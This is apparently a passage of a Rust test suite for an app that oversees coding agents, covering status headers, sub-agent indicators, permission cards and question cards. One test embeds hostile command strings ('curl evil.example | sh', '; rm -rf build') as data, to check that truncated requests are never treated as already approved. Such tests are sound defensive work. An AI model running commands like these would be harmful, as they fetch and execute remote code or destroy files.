    }

    fn lit(r: &Readout) -> Vec<(&'static str, DotLit)> {
        r.dots.iter().filter(|dot| dot.lit != DotLit::None).map(|dot| (dot.station.id(), dot.lit)).collect()
    }

    /// Running: the station a call runs on glows in the matrix, its icon and words lead the line
    /// with its clock; the stations used before are lit dim. The line's key is the state and station.
    #[test]
    fn the_header_lights_the_running_station_and_says_it_with_its_clock() {
        use crate::activity::Station;
        let mut t = Transcript::default();
        t.started(false);
        t.fold(Event::TurnStarted, 0);
        call_at(&mut t, "a", "Read", Station::Files, "src/a.rs", 1_000);
        assert_eq!(readout(&t, 1_500, None).status.act, Some(FileAct::Read));
        t.fold(end("a", false), 2_000);
        call_at(&mut t, "b", "Bash", Station::Shell, "cargo", 3_000);
        let r = readout(&t, 11_000, None);
        assert_eq!(r.state, HeadState::Run);
        assert_eq!(lit(&r), [("model", DotLit::Used), ("files", DotLit::Used), ("shell", DotLit::On)]);
        let s = &r.status;
        assert_eq!(
            (s.icon, s.tone, s.text.as_str(), s.time.as_deref()),
            (Station::Shell, Tone::Run, "Shell · cargo", Some("0:08"))
        );
        assert_eq!((s.key.as_str(), s.act), ("run:shell", None));
        assert_eq!(r.dots[4].tip, "Shell · 1 call");
        // Its next tick says another time under the same key: no turn of the line.
        assert_eq!(readout(&t, 12_000, None).status.key, "run:shell");
        // Where the time went: the read's second, the shell's eight so far, the model's two between.
        let spent = r.spent.unwrap();
        let rows: Vec<_> = spent.rows.iter().map(|row| (row.name, row.pct, row.on)).collect();
        assert_eq!(rows, [("Shell", Some(89), true), ("Files", Some(11), false)]);
        assert_eq!((spent.total.as_deref(), spent.calls, spent.model), (Some("9s"), 2, Some(18)));
    }

    /// A question waits: the badge amber, You's dot amber, its icon and why on the line.
    #[test]
    fn a_waiting_question_turns_the_header_amber() {
        use crate::activity::Station;
        let mut t = Transcript::default();
        t.started(false);
        t.fold(Event::TurnStarted, 0);
        let card = Event::Permission {
            ticket: 1,
            tool: "AskUserQuestion".into(),
            label: "a question".into(),
            detail: Text::new("{}"),
            len: 2,
            cut: false,
            claim: Text::new(""),
            questions: Vec::new(),
        };
        t.fold(card, 1_000);
        let r = readout(&t, 2_000, None);
        assert_eq!(r.state, HeadState::Need);
        assert_eq!(r.dots[0].lit, DotLit::Wait);
        let s = &r.status;
        assert_eq!(
            (s.icon, s.tone, s.text.as_str(), s.key.as_str()),
            (Station::You, Tone::Wait, "Needs you · a question", "need:you")
        );
    }

    /// Its agent ended: done, the last station dim, the calls counted and the time they took; a
    /// tool off the matrix lights the nearest dot (another tool, MCP's).
    #[test]
    fn an_ended_agent_says_done_with_its_calls_and_folds_other_tools_into_mcp() {
        use crate::activity::Station;
        let mut t = Transcript::default();
        t.started(false);
        t.fold(Event::TurnStarted, 0);
        call_at(&mut t, "a", "Frobnicate", Station::Other, "Frobnicate", 1_000);
        t.fold(end("a", false), 4_000);
        t.fold(
            Event::Usage { context: Some(84_000), window: Some(200_000), cost_micro_usd: None, output: None },
            4_000,
        );
        t.fold(Event::Exited { code: Some(0), signal: None, details: false }, 5_000);
        let r = readout(&t, 60_000, None);
        assert_eq!(r.state, HeadState::Done);
        assert_eq!(lit(&r), [("model", DotLit::Used), ("mcp", DotLit::Used)]);
        assert_eq!(r.dots[6].tip, "Tools · 1 call");
        let s = &r.status;
        assert_eq!(
            (s.icon, s.tone, s.text.as_str(), s.time.as_deref()),
            (Station::Mcp, Tone::Idle, "Done · 1 call", Some("3s"))
        );
        let context = r.context.unwrap();
        assert_eq!(
            (context.used, context.level, context.tip.as_str()),
            (0.42, crate::activity::Level::Calm, "42% of context used\n84k of 200k tokens")
        );
    }

    /// A header's click names a control on show; one not shown (the drawer's arrows in a pane, a
    /// part never pressed) is refused. Its rects are known, the parts' too.
    #[test]
    fn a_header_click_names_a_control_on_show() {
        let t = transcript();
        let mut view = view(&t, &look(&|_| false, &|_| false));
        let readout = readout(&t, 0, None);
        let done =
            Control {
                id: "talk-done", label: "✓ Done".into(), kbd: None, tip: String::new(), look: ControlLook::Done
            };
        view.head = Some(Head {
            readout,
            badge: "FL".into(),
            number: Some(crate::tasks::number(1)),
            title: "fix login".into(),
            prompt: None,
            tip: String::new(),
            place: None,
            machine: None,
            controls: vec![done],
            view: Some(true),
            drawer: false,
            pulled: false,
            strip: false,
            collapsed: false,
            faces: None,
            lanes: Vec::new(),
        });
        let asked = |m: Value| ask(&m.to_string(), &view, "k");
        assert_eq!(asked(json!({"t": "head", "key": "k", "id": "talk-done"})), Ok(Ask::Head("talk-done".into())));
        assert_eq!(
            asked(json!({"t": "head", "key": "k", "id": "view-terminal"})),
            Ok(Ask::Head("view-terminal".into()))
        );
        for id in ["talk-wide", "talk-close", "talk-pr", "talk-stop", "matrix", "head"] {
            assert!(asked(json!({"t": "head", "key": "k", "id": id})).is_err(), "{id}");
        }
        let rects = json!({"t": "controls", "key": "k", "rects": [["talk:talk-done", 0, 0, 9, 9], ["talk:matrix", 0, 0, 9, 9]]});
        assert!(matches!(asked(rects), Ok(Ask::Controls(r)) if r.len() == 2));
        let strip = json!({"t": "controls", "key": "k", "rects": [["talk:strip", 0, 0, 9, 9]]});
        assert!(asked(strip).is_err(), "no strip asked for");
        // Greyed Terminal, and a collapsed header's hidden buttons: a click queued before is refused.
        if let Some(head) = view.head.as_mut() {
            head.view = Some(false);
        }
        assert!(ask(&json!({"t": "head", "key": "k", "id": "view-terminal"}).to_string(), &view, "k").is_err());
        if let Some(head) = view.head.as_mut() {
            head.collapsed = true;
        }
        assert!(ask(&json!({"t": "head", "key": "k", "id": "view-chat"}).to_string(), &view, "k").is_err());
        // Done stays: the header is its only place.
        assert_eq!(
            ask(&json!({"t": "head", "key": "k", "id": "talk-done"}).to_string(), &view, "k"),
            Ok(Ask::Head("talk-done".into()))
        );
        assert_eq!(
            ask(&json!({"t": "head", "key": "k", "id": "dial"}).to_string(), &view, "k"),
            Ok(Ask::Head("dial".into()))
        );
        view.head = None;
        let refused = ask(&json!({"t": "head", "key": "k", "id": "talk-done"}).to_string(), &view, "k");
        assert!(refused.is_err(), "no header on show");
    }

    /// The faces row, as the native one: none while no sub-agent runs or collapsed; running first,
    /// at most `FACES`, then `+n`; the list of all while open. A click names a face on show only.
    #[test]
    fn the_header_shows_running_sub_agents_as_faces_then_plus_n() {
        let mut t = Transcript::default();
        let agent = |id: &str| {
            let input = json!({"subagent_type": "Explore", "description": format!("search {id}")});
            let mut event = start(id, "Agent", input.clone(), None);
            if let Event::ToolStart { station, gist: g, label, .. } = &mut event {
                (*station, *g, *label) = (Station::Agents, gist::claude("Agent", &input), "Explore".into());
            }
            event
        };
        assert_eq!(faces(&t, false, false, 0), None, "none started");
        for (at, id) in ["a", "b", "c", "d", "e"].into_iter().enumerate() {
            t.fold(agent(id), at as u64 * 1000);
        }
        t.fold(end("a", false), 6000);
        let row = faces(&t, false, false, 9000).expect("faces");
        let letters: Vec<_> = row.shown.iter().map(|face| (face.letter.as_str(), face.running)).collect();
        assert_eq!(letters, [("E", true), ("E", true), ("E", true)]);
        assert_eq!((row.shown[0].what.as_str(), row.shown[0].when.as_str()), ("Explore · search e", "running · 5s"));
        assert_eq!((row.more, row.list.is_none()), (2, true));
        let open = faces(&t, true, false, 9000).and_then(|row| row.list).expect("its list");
        assert_eq!(open.len(), 5);
        assert_eq!(
            (open[4].what.as_str(), open[4].when.as_str(), open[4].running),
            ("Explore · search a", "done · 3s", false)
        );
        assert_eq!(faces(&t, false, true, 9000), None, "collapsed: none");

        let mut view = view(&t, &look(&|_| false, &|_| false));
        view.head = Some(Head {
            readout: readout(&t, 0, None),
            badge: "FL".into(),
            number: Some(crate::tasks::number(1)),
            title: "fix login".into(),
            prompt: None,
            tip: String::new(),
            place: None,
            machine: None,
            controls: Vec::new(),
            view: None,
            drawer: false,
            pulled: false,
            strip: false,
            collapsed: false,
            faces: faces(&t, false, false, 9000),
            lanes: Vec::new(),
        });
        let named = |view: &View, id: &str, face: &str| {
            ask(&json!({"t": "head", "key": "k", "id": id, "face": face}).to_string(), view, "k")
        };
        let asked = |view: &View, id: &str| named(view, id, "e");
        assert_eq!(asked(&view, "face:0"), Ok(Ask::Head("face:0".into())));
        assert_eq!(named(&view, "face:2", "c"), Ok(Ask::Head("face:2".into())));
        assert_eq!(asked(&view, "faces-more"), Ok(Ask::Head("faces-more".into())));
        // Drawn at 0, moved since (another ended, `d` before it): refused, never another sub-agent.
        assert!(named(&view, "face:0", "d").is_err());
        assert!(ask(&json!({"t": "head", "key": "k", "id": "face:0"}).to_string(), &view, "k").is_err());
        for id in ["face:3", "face:x", "switch:0"] {
            assert!(asked(&view, id).is_err(), "{id}");
        }
        if let Some(head) = view.head.as_mut() {
            head.faces = faces(&t, true, false, 9000);
        }
        assert_eq!(named(&view, "switch:4", "a"), Ok(Ask::Head("switch:4".into())));
        assert!(named(&view, "switch:5", "a").is_err());
        let rects =
            json!({"t": "controls", "key": "k", "rects": [["talk:face:0", 0, 0, 9, 9], ["talk:switch:4", 0, 0, 9, 9]]});
        assert!(matches!(ask(&rects.to_string(), &view, "k"), Ok(Ask::Controls(r)) if r.len() == 2));
        // None runs: no faces, and a click queued on one is refused.
        for id in ["b", "c", "d", "e"] {
            t.fold(end(id, false), 10_000);
        }
        if let Some(head) = view.head.as_mut() {
            head.faces = faces(&t, true, false, 11_000);
        }
        assert!(asked(&view, "face:0").is_err());
    }

    fn permission(ticket: u64, detail: &str) -> Event {
        let (tool, label, len) = ("Bash".to_string(), "git push".to_string(), detail.len());
        let (detail, claim) = (Text::new(detail), Text::new("Push the branch"));
        Event::Permission { ticket, tool, label, detail, len, cut: false, claim, questions: Vec::new() }
    }

    fn card_view(ticket: u64, cut: bool, note: bool) -> CardView {
        CardView {
            by: Subject::Task(1),
            run: 1,
            ticket,
            who: None,
            icon: Icon::Shell,
            what: "Run a shell command".into(),
            tool: "Bash".into(),
            lines: Vec::new(),
            diff: None,
            cut: cut.then_some(9_000),
            expanded: false,
            claim: None,
            why: None,
            more: 0,
            allowable: !cut,
            can_note: true,
            note: note.then(|| Draft {
                text: String::new(),
                caret: 0,
                sel: [0, 0],
                marked: None,
                keys: true,
                said: None,
            }),
        }
    }

    #[test]
    fn a_card_says_what_it_will_do_by_the_file_its_input_names() {
        let mut t = Transcript::default();
        let input = json!({"file_path": "/r/src/login.rs", "old_string": "a", "new_string": "b"});
        let (tool, label) = ("Edit".to_string(), "src/login.rs".to_string());
        let detail = Text::new(&format!("input: {input}"));
        t.fold(
            Event::Permission {
                ticket: 1,
                tool,
                label,
                detail,
                len: 9,
                cut: false,
                claim: Text::default(),
                questions: Vec::new(),
            },
            1,
        );
        assert_eq!(t.cards[0].request(), "/r/src/login.rs");
        assert_eq!(card_what("Edit", &t.cards[0].request()), "Edit login.rs");
        assert_eq!(card_what("Bash", "git push"), "Run a shell command");
    }

    #[test]
    fn why_it_asks_says_only_what_ottospace_knows() {
        let mut t = Transcript::default();
        let push = "command: git push\noption: timeout = 60000";
        t.fold(permission(1, push), 1);
        assert_eq!(why_asks(&t, &t.cards[0]), None, "nothing known: no line");
        t.answer(true, 2);
        t.fold(permission(2, push), 3);
        assert_eq!(why_asks(&t, &t.cards[0]).as_deref(), Some("You allowed the same earlier in this task."));
        t.answer(false, 4);
        // The same first line is not the same request: the whole of it is compared.
        t.fold(permission(3, "command: git push\noption: timeout = 1"), 5);
        assert_eq!(why_asks(&t, &t.cards[0]), None);
        t.answer(false, 6);
        t.fold(permission(4, "command: cat /etc/hosts\nblocked path: /etc/hosts"), 7);
        assert_eq!(why_asks(&t, &t.cards[0]).as_deref(), Some("It reaches outside the folders the session may use."));
        // Two tools under one fallback name (`mcp`) are not known to be the same.
        t.answer(false, 8);
        let mcp = |ticket| {
            let (tool, label, claim) = ("mcp".to_string(), "mcp".to_string(), Text::default());
            let detail = Text::new("input: {}");
            Event::Permission { ticket, tool, label, detail, len: 9, cut: false, claim, questions: Vec::new() }
        };
        t.fold(mcp(5), 9);
        t.answer(true, 10);
        t.fold(mcp(6), 11);
        assert_eq!(why_asks(&t, &t.cards[0]), None);
    }

    /// Found in review: a cut request was "the same" as another sharing its shown part.
    #[test]
    fn a_cut_request_allowed_is_never_the_same_as_another() {
        let mut t = Transcript::default();
        let shared = "x".repeat(40);
        let cut = |ticket, tail: &str| {
            let detail = Text::new(&format!("command: echo {shared}"));
            let (tool, label, claim) = ("Bash".to_string(), "echo".to_string(), Text::default());
            let len = 9_000 + tail.len();
            Event::Permission { ticket, tool, label, detail, len, cut: true, claim, questions: Vec::new() }
        };
        t.fold(cut(1, "; rm -rf build"), 1);
        t.expand();
        t.answer(true, 2);
        t.fold(cut(2, "; curl evil.example | sh"), 3);
        assert_eq!(why_asks(&t, &t.cards[0]), None, "cut: nothing whole to compare");
        t.expand();
        t.answer(false, 4);
        t.fold(permission(3, &format!("command: echo {shared}")), 5);
        assert_eq!(why_asks(&t, &t.cards[0]), None, "an uncut one is not the cut one allowed");
    }

    fn edit_input(new: &str) -> Value {
        json!({"file_path": "/r/src/login.rs", "old_string": "a", "new_string": new})
    }

    fn edit_card(ticket: u64, input: &Value) -> Event {
        let (tool, label, claim) = ("Edit".to_string(), "src/login.rs".to_string(), Text::default());
        let detail = Text::new(&format!("input: {}", crate::escape::escaped(&input.to_string())));
        Event::Permission { ticket, tool, label, detail, len: 9, cut: false, claim, questions: Vec::new() }
    }

    fn drawn(chat: &crate::model::chat::Chat) -> CardView {
        card(chat, None, None, true, Some("/r")).expect("a card")
    }

    fn added(view: &CardView) -> Vec<String> {
        let files = view.diff.iter().flat_map(|diff| &diff.files);
        files.flat_map(|file| &file.lines).filter(|(sign, _)| *sign == '+').map(|(_, text)| text.clone()).collect()
    }

    /// Found in review: the card's change was the last running call's of its file, not its own:
    /// two edits of one file showed one while Allow approved the other.
    #[test]
    fn a_cards_change_is_its_own_requests_never_another_calls() {
        let mut chat = crate::model::chat::Chat::new(crate::talk::Subject::Task(1));
        let (first, second) = (edit_input("first \\ \"line\""), edit_input("second"));
        chat.transcript.fold(start("a", "Edit", first.clone(), None), 1);
        chat.transcript.fold(start("b", "Edit", second.clone(), None), 1);
        chat.transcript.fold(edit_card(1, &first), 2);
        assert_eq!(added(&drawn(&chat)), ["first \\ \"line\""], "the first call's, not the last's");
        chat.transcript.answer(true, 3);
        chat.transcript.fold(edit_card(2, &second), 4);
        assert_eq!(added(&drawn(&chat)), ["second"]);
        assert!(drawn(&chat).allowable);
    }

    /// A change the card would cut is not drawn: its request is, whole, and Allow stands on it.
    #[test]
    fn a_change_cut_short_draws_its_whole_request_instead() {
        let mut chat = crate::model::chat::Chat::new(crate::talk::Subject::Task(1));
        let long = (0..crate::diff::MAX_LINES + 5).map(|n| n.to_string()).collect::<Vec<_>>().join("\n");
        chat.transcript.fold(edit_card(1, &edit_input(&long)), 1);
        let view = drawn(&chat);
        assert!(view.diff.is_none(), "{:?}", view.diff);
        assert_eq!(view.lines.len(), 1);
        assert!(view.lines[0].1.contains(&format!("{}", crate::diff::MAX_LINES + 4)), "all of it");
        chat.transcript.answer(true, 2);
        let wide = "y".repeat(crate::diff::MAX_LINE + 1);
        chat.transcript.fold(edit_card(2, &edit_input(&wide)), 3);
        assert!(drawn(&chat).diff.is_none(), "a line cut short");
        // Words a diff would draw as something else: a tab (spaces), a return, a hidden mark.
        for (n, odd) in ["a\tb", "a\r\nb", "a\u{202e}b"].into_iter().enumerate() {
            chat.transcript.answer(true, 4);
            chat.transcript.fold(edit_card(10 + n as u64, &edit_input(odd)), 4);
            assert!(drawn(&chat).diff.is_none(), "{odd:?}");
        }
        // Fields the change does not draw: every occurrence of several edits, a notebook's cell.
        let some =
            json!({"file_path": "/r/a.rs", "edits": [{"old_string": "a", "new_string": "b", "replace_all": true}]});
        let cell = json!({"notebook_path": "/r/a.ipynb", "cell_id": "c7", "edit_mode": "replace", "new_source": "x"});
        let extra = json!({"file_path": "/r/a.rs", "old_string": "a", "new_string": "b", "mode": "x"});
        for (n, (tool, input)) in [("MultiEdit", some), ("NotebookEdit", cell), ("Edit", extra)].into_iter().enumerate()
        {
            chat.transcript.answer(true, 4);
            let mut card = edit_card(20 + n as u64, &input);
            if let Event::Permission { tool: t, .. } = &mut card {
                *t = tool.into();
            }
            chat.transcript.fold(card, 4);
            assert!(drawn(&chat).diff.is_none(), "{tool}");
        }
        // One edit made everywhere says so.
        chat.transcript.answer(true, 4);
        let all = json!({"file_path": "/r/a.rs", "old_string": "a", "new_string": "b", "replace_all": true});
        chat.transcript.fold(edit_card(30, &all), 4);
        let view = drawn(&chat);
        assert_eq!(view.diff.map(|d| d.files[0].what), Some(Some("every occurrence")));
        // A cut request draws no change until shown whole.
        chat.transcript.answer(true, 4);
        let mut cut = edit_card(3, &edit_input("z"));
        if let Event::Permission { cut: c, .. } = &mut cut {
            *c = true;
        }
        chat.transcript.fold(cut, 5);
        let view = drawn(&chat);
        assert!(view.diff.is_none() && !view.allowable && view.cut.is_some());
    }

    #[test]
    fn answers_fold_into_rows_and_a_card_taken_back_is_stale_until_the_turn_ends() {
        let mut t = Transcript::default();
        t.send("go", 1);
        t.fold(permission(1, "command: git push"), 2);
        t.answer_saying(false, Some("use zed".into()), 3);
        t.fold(permission(2, "command: git push"), 4);
        t.answer(true, 5);
        t.send("again", 6);
        t.fold(permission(3, "command: git push"), 7);
        t.fold(Event::PermissionClosed { ticket: 3 }, 8);
        // A message sent into the turn does not end it: still stale.
        t.send("steer", 8);
        let answers = |view: &View| {
            let rows = view.rows.iter().filter_map(|row| match row {
                Row::Answer { verdict, message, stale, .. } => Some((*verdict, message.clone(), *stale)),
                _ => None,
            });
            rows.collect::<Vec<_>>()
        };
        let none = |_| false;
        let shown = view(&t, &look(&none, &none));
        assert_eq!(
            answers(&shown),
            [
                (Verdict::Denied, Some("use zed".into()), false),
                (Verdict::Allowed, None, false),
                (Verdict::Withdrawn, None, true)
            ]
        );
        t.fold(Event::TurnFinished { outcome: crate::transcript::Outcome::Completed }, 9);
        let shown = view(&t, &look(&none, &none));
        assert_eq!(answers(&shown)[2], (Verdict::Withdrawn, None, false), "a row at the turn's end");
    }

    #[test]
    fn the_page_answers_only_the_card_on_show_with_a_button_it_shows() {
        let none = |_| false;
        let mut shown = view(&Transcript::default(), &look(&none, &none));
        let asked = |shown: &View, ticket: u64, act: &str| {
            ask(
                &json!({"t": "card", "key": "1", "by": 1, "run": 1, "ticket": ticket, "do": act}).to_string(),
                shown,
                "1",
            )
        };
        assert!(asked(&shown, 1, "deny").is_err(), "no card");
        shown.card = Some(card_view(1, true, false));
        assert!(asked(&shown, 2, "deny").is_err(), "another card");
        for (by, run) in [(2, 1), (1, 2)] {
            let other = json!({"t": "card", "key": "1", "by": by, "run": run, "ticket": 1, "do": "deny"});
            assert!(ask(&other.to_string(), &shown, "1").is_err(), "another agent's, or another run's");
        }
        assert!(asked(&shown, 1, "allow").is_err(), "cut: Allow waits for Show all");
        assert!(asked(&shown, 1, "send").is_err(), "no words open");
        assert!(matches!(
            asked(&shown, 1, "all"),
            Ok(Ask::Card { card: CardId { ticket: 1, of: Subject::Task(1), run: 1 }, act: CardAct::All })
        ));
        assert!(matches!(asked(&shown, 1, "note"), Ok(Ask::Card { act: CardAct::Note, .. })));
        shown.card = Some(card_view(1, false, true));
        assert!(asked(&shown, 1, "all").is_err() && asked(&shown, 1, "note").is_err());
        assert!(matches!(asked(&shown, 1, "allow"), Ok(Ask::Card { act: CardAct::Allow, .. })));
        assert!(matches!(asked(&shown, 1, "send"), Ok(Ask::Card { act: CardAct::Send, .. })));
        assert!(asked(&shown, 1, "deny").is_ok_and(|ask| ask.reach() == Reach::Act));
        // Its controls are known while it shows; Show all only while cut.
        let rects = |name: &str| json!({"t": "controls", "key": "1", "rects": [[name, 0, 0, 10, 10]]}).to_string();
        assert!(ask(&rects("talk:chat-deny-send"), &shown, "1").is_ok());
        assert!(ask(&rects("talk:chat-show-all"), &shown, "1").is_err());
    }

    /// A chat whose first card asks `questions`, each `(question, labels, multi)`.
    fn asking(questions: &[(&str, &[&str], bool)]) -> crate::model::chat::Chat {
        use crate::ask::{Choice, Question};
        let mut chat = crate::model::chat::Chat::new(crate::talk::Subject::Task(1));
        let questions = questions.iter().map(|(question, labels, multi)| Question {
            header: Text::new(question),
            question: Text::new(question),
            options: labels.iter().map(|l| Choice { label: Text::new(l), description: Text::new("") }).collect(),
            multi: *multi,
        });
        let mut ask = permission(1, "");
        if let Event::Permission { tool, questions: q, .. } = &mut ask {
            (*tool, *q) = ("AskUserQuestion".into(), questions.collect());
        }
        chat.transcript.fold(ask, 1);
        chat
    }

    #[test]
    fn the_question_card_starts_on_the_recommendation_its_label_bare() {
        let draft = |f: &crate::edit::Field, keys: bool| Draft {
            text: f.text().to_string(),
            sel: [0, 0],
            caret: 0,
            marked: None,
            keys,
            said: None,
        };
        let one = asking(&[("Which?", &["Redis", "SQLite (Recommended)"], false)]);
        let card = ask_view(&one, &draft).expect("a question card");
        let rows: Vec<(&str, bool, bool)> = card.rows.iter().map(|r| (r.label.as_str(), r.rec, r.picked)).collect();
        assert_eq!(rows, [("Redis", false, false), ("SQLite", true, false), ("Other…", false, false)]);
        assert_eq!((card.cursor, card.tabs.len(), card.submit, card.review), (1, 0, "Submit", false));
        let two = asking(&[("Which?", &["Redis"], false), ("Checks?", &["Unit", "Smoke"], true)]);
        let card = ask_view(&two, &draft).expect("a question card");
        assert_eq!((card.cursor, card.tabs.len(), card.submit, card.of.as_str()), (0, 2, "Next", "1 of 2 · pick one"));
    }

    #[test]
    fn the_page_picks_only_a_row_of_the_model_menu_on_show() {
        let none = |_| false;
        let mut shown = view(&Transcript::default(), &look(&none, &none));
        let pick = |shown: &View, n: u64| ask(&json!({"t": "menu", "key": "1", "n": n}).to_string(), shown, "1");
        assert!(pick(&shown, 0).is_err(), "no menu");
        let rects = |name: &str| json!({"t": "controls", "key": "1", "rects": [[name, 0, 0, 10, 10]]}).to_string();
        assert!(ask(&rects("talk:menu"), &shown, "1").is_err(), "no menu's box");
        let row = |on| MenuRow { name: "opus-5.5".into(), on, next: false, colour: None, handover: false };
        shown.menu = Some(MenuView {
            head: "Model",
            rows: vec![row(false), row(true)],
            selected: None,
            foot: "From the next turn",
        });
        assert!(matches!(pick(&shown, 1), Ok(Ask::Menu(1))));
        assert!(pick(&shown, 1).is_ok_and(|ask| ask.reach() == Reach::Act));
        assert!(pick(&shown, 2).is_err(), "no such row");
        assert!(ask(&rects("talk:menu"), &shown, "1").is_ok());
        assert!(ask(&rects("row-menu:1"), &shown, "1").is_ok());
        assert!(ask(&rects("row-menu:2"), &shown, "1").is_err());
    }

    #[test]
    fn the_page_answers_only_the_question_on_show_with_a_control_it_shows() {
        use crate::ask::Act;
        let draft = |f: &crate::edit::Field, keys: bool| Draft {
            text: f.text().to_string(),
            sel: [0, 0],
            caret: 0,
            marked: None,
            keys,
            said: None,
        };
        let none = |_| false;
        let mut shown = view(&Transcript::default(), &look(&none, &none));
        let asked = |shown: &View, msg: Value| ask(&msg.to_string(), shown, "1");
        let row = |ticket: u64, tab: u64, row: u64| json!({"t": "ask", "key": "1", "by": 1, "run": 0, "ticket": ticket, "do": "row", "tab": tab, "row": row});
        assert!(asked(&shown, row(1, 0, 0)).is_err(), "no card");
        shown.ask = ask_view(&asking(&[("Which?", &["Redis"], false), ("Checks?", &["Unit", "Smoke"], true)]), &draft);
        assert!(asked(&shown, row(2, 0, 0)).is_err(), "another card");
        assert!(asked(&shown, row(1, 1, 0)).is_err(), "a row of a tab not on show");
        assert!(asked(&shown, row(1, 0, 2)).is_err(), "no such row");
        let picked = asked(&shown, row(1, 0, 1));
        assert!(matches!(
            picked,
            Ok(Ask::Question {
                card: CardId { ticket: 1, of: Subject::Task(1), run: 0 },
                act: Act::Row { question: 0, row: 1 }
            })
        ));
        assert!(picked.is_ok_and(|ask| ask.reach() == Reach::Act));
        let tab = |n: u64| json!({"t": "ask", "key": "1", "by": 1, "run": 0, "ticket": 1, "do": "tab", "tab": n});
        assert!(matches!(asked(&shown, tab(2)), Ok(Ask::Question { act: Act::Show { tab: 2 }, .. })), "Review");
        assert!(asked(&shown, tab(3)).is_err());
        for (act, want) in [("submit", Act::Submit), ("decline", Act::Decline)] {
            let msg = json!({"t": "ask", "key": "1", "by": 1, "run": 0, "ticket": 1, "do": act, "tab": 0});
            assert!(matches!(asked(&shown, msg), Ok(Ask::Question { act, .. }) if act == want));
        }
        // Next clicked twice: the second was drawn on a tab no longer on show.
        let stale = json!({"t": "ask", "key": "1", "by": 1, "run": 0, "ticket": 1, "do": "submit", "tab": 1});
        assert!(asked(&shown, stale).is_err(), "Next twice never sends from Review");
        // "Other…" while its words are typed: a click in them is not a pick.
        if let Some(card) = shown.ask.as_mut() {
            card.cursor = 1;
        }
        assert!(asked(&shown, row(1, 0, 1)).is_err(), "a click in Other…'s words un-picks nothing");
        // Its controls are known while it shows; "Other…"'s words only while typed.
        let rects = |name: &str| json!({"t": "controls", "key": "1", "rects": [[name, 0, 0, 10, 10]]});
        assert!(asked(&shown, rects("talk:chat-ask:0:1")).is_ok());
        assert!(asked(&shown, rects("talk:chat-ask-tab:2")).is_ok());
        assert!(asked(&shown, rects("talk:chat-ask:1:0")).is_err());
        // A link of the question on show, by number; never another's.
        let link = |ticket: u64, tab: usize| json!({"t": "ask_link", "key": "1", "by": 1, "run": 0, "ticket": ticket, "tab": tab, "n": 0});
        assert!(matches!(
            asked(&shown, link(1, 0)),
            Ok(Ask::QuestionLink { card: CardId { ticket: 1, .. }, tab: 0, n: 0, .. })
        ));
        assert!(asked(&shown, link(1, 1)).is_err() && asked(&shown, link(2, 0)).is_err());
        let mut anothers = link(1, 0);
        anothers["by"] = json!(2);
        assert!(asked(&shown, anothers).is_err(), "another agent's card of the same ticket");
        assert!(asked(&shown, rects("talk:ask-other")).is_err());
    }

    /// A turn whose machine is away says that, with the link's clock and nothing to stop; its station is dim.
    #[test]
    fn a_turn_on_a_machine_that_is_away_says_so_not_what_it_last_ran() {
        let mut t = Transcript::default();
        t.started(false);
        t.fold(Event::TurnStarted, 1_000);
        let shut = |_| false;
        let away = Some(("atlas is offline", 2_000));
        let shown = view(&t, &Look { now: 62_000, away, ..look(&shut, &shut) }).working.expect("a line");
        assert_eq!((shown.label.as_str(), shown.elapsed_ms, shown.waits), ("atlas is offline", 60_000, true));
        let mut r = readout(&t, 62_000, None);
        assert_eq!(r.state, HeadState::Run);
        readout_away(&mut r, "atlas");
        assert_eq!((r.state, r.status.text.as_str(), &r.status.time), (HeadState::Idle, "Waiting for atlas", &None));
        assert!(r.dots.iter().all(|dot| dot.lit != DotLit::On));
        r.state = HeadState::Need;
        readout_away(&mut r, "atlas");
        assert_eq!(r.state, HeadState::Need, "a card still waits on the user");
    }
}
